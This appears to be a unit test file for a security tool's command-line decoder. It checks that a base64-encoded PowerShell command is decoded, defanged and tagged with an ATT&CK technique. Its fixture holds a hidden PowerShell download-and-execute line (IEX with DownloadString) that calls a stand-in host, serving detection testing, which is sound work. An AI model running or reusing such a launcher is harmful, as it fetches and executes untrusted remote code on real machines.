"""Unit tests for payload decoding.  Run:  python -m pytest  (or python tests/test_decode.py)"""
import base64
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from vigilx import decode  # noqa: E402


def _enc_ps(script: str) -> str:
    b64 = base64.b64encode(script.encode("utf-16-le")).decode()
    return f"powershell.exe -nop -w hidden -enc {b64}"


def test_decode_encoded_powershell():
    script = "IEX (New-Object Net.WebClient).DownloadString('https://cdn-sync.app/v1/s')"
    cmd = _enc_ps(script)
    d = decode.decode_command_line(cmd)
    assert d is not None
    assert "DownloadString" in d.decoded
    assert "hxxps://cdn-sync[.]app" in d.decoded      # defanged
    assert d.steps and "Base64-decode" in d.steps
    assert "T1059.001" in d.yields


def test_no_payload_returns_none():
    assert decode.decode_command_line("whoami /all") is None


if __name__ == "__main__":
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            fn()
            print("ok", name)
    print("all decode tests passed")
